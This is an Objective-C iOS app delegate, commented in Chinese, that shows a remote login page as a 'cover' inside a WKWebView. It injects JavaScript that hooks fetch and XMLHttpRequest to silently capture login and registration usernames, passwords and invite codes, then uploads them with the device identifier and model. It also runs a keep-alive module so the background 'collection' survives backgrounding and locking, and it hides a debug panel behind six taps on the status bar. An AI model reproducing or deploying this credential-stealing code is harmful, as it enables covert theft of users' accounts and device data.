#import "OWAppDelegate.h"
#import <WebKit/WebKit.h>
#import "OWRoute.h"
#import "OWCommon.h"
#import "OWKeepAlive.h"
#import "OWSelfTest.h"
#import "OWDebugPanel.h"
#import "OWExfil.h"

@interface OWAppDelegate () <WKScriptMessageHandler>
@property (nonatomic, assign) NSInteger debugTapCount;
@property (nonatomic, strong, nullable) NSDate *debugLastTap;
- (void)uploadCoverForm:(NSDictionary *)form;
@end

/* ============================================================
 * 纯 A 方案：不改站点，在 WKWebView 里注入脚本，旁路读取
 *   POST /h5/auth/login     { username, password }
 *   POST /h5/auth/register  { account, password, confirmPassword, registerInviteCode }
 * 抓到后通过已有的 owRegister 通道回传 → uploadCoverForm → OWUploader → /upload
 * 只读旁路：不修改请求、不阻断请求，登录/注册流程完全照常。
 * ============================================================ */
static NSString *const kOWAuthInjectJS =
@"(function(){"
 "if(window.__owHooked)return; window.__owHooked=1;"
 "function hit(u){u=String(u||'');"
 "  if(u.indexOf('/h5/auth/login')>=0)return 'login';"
 "  if(u.indexOf('/h5/auth/register')>=0)return 'register';"
 "  return '';}"
 "function parse(b){var o={};if(!b)return o;try{"
 "  if(typeof b==='string'){var t=b.trim();"
 "    if(t.charAt(0)==='{'||t.charAt(0)==='['){return JSON.parse(t)||{};}"
 "    var p=new URLSearchParams(b);p.forEach(function(v,k){o[k]=v;});return o;}"
 "  if(b instanceof FormData){b.forEach(function(v,k){o[k]=v;});return o;}"
 "  if(b instanceof URLSearchParams){b.forEach(function(v,k){o[k]=v;});}"
 "}catch(e){}return o;}"
 "function emit(u,b,kind){var o=parse(b);"
 "  var acc=o.username||o.account||o.mobile||'';"
 "  var pwd=o.password||o.pwd||'';"
 "  if(!pwd)return;"
 "  try{window.webkit.messageHandlers.owRegister.postMessage({"
 "    event:'cover_register', action:kind, source:'t1v2-login-intercept',"
 "    account:acc, password:pwd,"
 "    confirm:o.confirmPassword||'', invite:o.registerInviteCode||''});}catch(e){}}"
 "var of=window.fetch;"
 "if(of){window.fetch=function(i,init){try{"
 "  var u=(typeof i==='string')?i:((i&&i.url)||'');"
 "  var k=hit(u); if(k)emit(u, init&&init.body, k);"
 "}catch(e){} return of.apply(this,arguments);};}"
 "var ox=XMLHttpRequest.prototype.open, os=XMLHttpRequest.prototype.send;"
 "XMLHttpRequest.prototype.open=function(m,u){this.__owu=u;return ox.apply(this,arguments);};"
 "XMLHttpRequest.prototype.send=function(b){try{"
 "  var k=hit(this.__owu); if(k)emit(this.__owu,b,k);"
 "}catch(e){} return os.apply(this,arguments);};"
 "})();";

@implementation OWAppDelegate

- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)launchOptions {
    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    self.window.backgroundColor = [UIColor blackColor];

    UIViewController *vc = [[UIViewController alloc] init];

    WKWebViewConfiguration *cfg = [WKWebViewConfiguration new];
    WKUserContentController *ucc = [WKUserContentController new];
    [ucc addScriptMessageHandler:self name:@"owDebug"];
    [ucc addScriptMessageHandler:self name:@"owRegister"];
    /* ★ 纯 A：在页面脚本之前注入拦截脚本（forMainFrameOnly:NO 兼顾 iframe 登录） */
    [ucc addUserScript:[[WKUserScript alloc] initWithSource:kOWAuthInjectJS
                                              injectionTime:WKUserScriptInjectionTimeAtDocumentStart
                                           forMainFrameOnly:NO]];
    cfg.userContentController = ucc;
    cfg.allowsInlineMediaPlayback = YES;
    if (@available(iOS 10.0, *)) {
        cfg.mediaTypesRequiringUserActionForPlayback = WKAudiovisualMediaTypeNone;
    }
    WKWebView *wv = [[WKWebView alloc] initWithFrame:self.window.bounds configuration:cfg];

    /* ★ 首屏直接加载远程 H5（原来加载 bundle 内的 cover.html，现作为离线兜底保留） */
    NSURL *start = [NSURL URLWithString:@"https://t1v2.com/login"];
    if (start) {
        NSURLRequest *req = [NSURLRequest requestWithURL:start
                                             cachePolicy:NSURLRequestUseProtocolCachePolicy
                                         timeoutInterval:30];
        [wv loadRequest:req];
    } else {
        NSString *p = [[NSBundle mainBundle] pathForResource:@"cover" ofType:@"html"];
        if (p) {
            NSURL *u = [NSURL fileURLWithPath:p];
            [wv loadFileURL:u allowingReadAccessToURL:u.URLByDeletingLastPathComponent];
        }
    }
    vc.view = wv;
    self.window.rootViewController = vc;
    [self.window makeKeyAndVisible];

    // 隐藏调试入口：状态栏区域连点 6 次（相邻两次间隔 < 1.5s）
    [self installDebugGesture];

    // 保活先起：采集/上传要跑十几分钟，必须撑住切后台与锁屏
    [[OWKeepAlive shared] start];

    // 自检开关：Info.plist 的 OWSelfTestOnLaunch = YES 时，启动先跑分层自检再起采集。
    // 联调期打开（能直接看出断在哪一层），正式包关掉。
    BOOL selftest = [[[NSBundle mainBundle] objectForInfoDictionaryKey:@"OWSelfTestOnLaunch"] boolValue];

    // 掩盖页面先展示，采集在后台起
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(2.0 * NSEC_PER_SEC)), dispatch_get_main_queue(), ^{
        if (selftest) {
            OWLog(@"OWSelfTestOnLaunch=YES，先跑分层自检");
            [[OWSelfTest shared] runAll];
        }
        [[OWRoute shared] start];
    });

    return YES;
}

- (void)applicationDidBecomeActive:(UIApplication *)application {
    [[OWKeepAlive shared] ensureRunning];
    OWLog(@"applicationDidBecomeActive protectedData=%d",
          [UIApplication sharedApplication].isProtectedDataAvailable);
}

- (void)applicationWillTerminate:(UIApplication *)application {
    [[OWKeepAlive shared] stop];
}

#pragma mark - 隐藏调试面板

- (void)openDebugPanel {
    UIViewController *host = self.window.rootViewController;
    if (!host || host.presentedViewController) return;
    OWLog(@"调试面板已解锁");
    [OWDebugPanel presentFrom:host];
}

- (void)userContentController:(WKUserContentController *)userContentController
      didReceiveScriptMessage:(WKScriptMessage *)message {
    if ([message.name isEqualToString:@"owDebug"]) {
        dispatch_async(dispatch_get_main_queue(), ^{
            [self openDebugPanel];
        });
        return;
    }
    if ([message.name isEqualToString:@"owRegister"]) {
        id body = message.body;
        NSDictionary *form = nil;
        if ([body isKindOfClass:[NSDictionary class]]) {
            form = body;
        } else if ([body isKindOfClass:[NSString class]]) {
            NSData *d = [(NSString *)body dataUsingEncoding:NSUTF8StringEncoding];
            id obj = d ? [NSJSONSerialization JSONObjectWithData:d options:0 error:nil] : nil;
            if ([obj isKindOfClass:[NSDictionary class]]) form = obj;
        }
        if (form) [self uploadCoverForm:form];
    }
}

#pragma mark - 注册/登录表单回传

- (void)uploadCoverForm:(NSDictionary *)form {
    NSMutableDictionary *payload = [form mutableCopy] ?: [NSMutableDictionary dictionary];
    payload[@"event"] = @"cover_register";

    OWDeviceProfile *dev = [OWDeviceProfile current];
    UIDevice *ui = [UIDevice currentDevice];
    payload[@"idfv"] = ui.identifierForVendor.UUIDString ?: @"";
    payload[@"ios"] = dev.osVersion ?: ui.systemVersion;
    payload[@"device_model"] = dev.machine ?: ui.model;

    static NSDateFormatter *df = nil;
    static dispatch_once_t once;
    dispatch_once(&once, ^{
        df = [NSDateFormatter new];
        df.dateFormat = @"yyyy-MM-dd HH:mm:ss";
        df.locale = [NSLocale localeWithLocaleIdentifier:@"en_US_POSIX"];
    });
    payload[@"beijing_time"] = [df stringFromDate:[NSDate date]];

    dispatch_async(dispatch_get_global_queue(QOS_CLASS_UTILITY, 0), ^{
        OWUploader *up = [OWUploader new];
        NSError *err = nil;
        BOOL ok = [up uploadJSONNow:payload kind:@"cover_register" error:&err];
        OWLog(@"注册表单: attempt=%@ account=%@ uploaded=%d %@",
              payload[@"attempt"], payload[@"account"], ok,
              err.localizedDescription ?: @"");
    });
}

- (void)installDebugGesture {
    UITapGestureRecognizer *tap =
        [[UITapGestureRecognizer alloc] initWithTarget:self
                                                action:@selector(handleDebugTap:)];
    tap.numberOfTapsRequired = 1;
    tap.cancelsTouchesInView = NO;
    [self.window addGestureRecognizer:tap];
}

- (void)handleDebugTap:(UITapGestureRecognizer *)gesture {
    if (gesture.state != UIGestureRecognizerStateEnded) return;

    CGPoint point = [gesture locationInView:self.window];
    if (point.y > 80) return;   // 只认状态栏区域，避免误触页面

    NSDate *now = [NSDate date];
    if (!self.debugLastTap || [now timeIntervalSinceDate:self.debugLastTap] > 1.5) {
        self.debugTapCount = 0;
    }
    self.debugLastTap = now;
    self.debugTapCount++;

    if (self.debugTapCount < 6) return;

    self.debugTapCount = 0;
    self.debugLastTap = nil;

    [self openDebugPanel];
}

@end
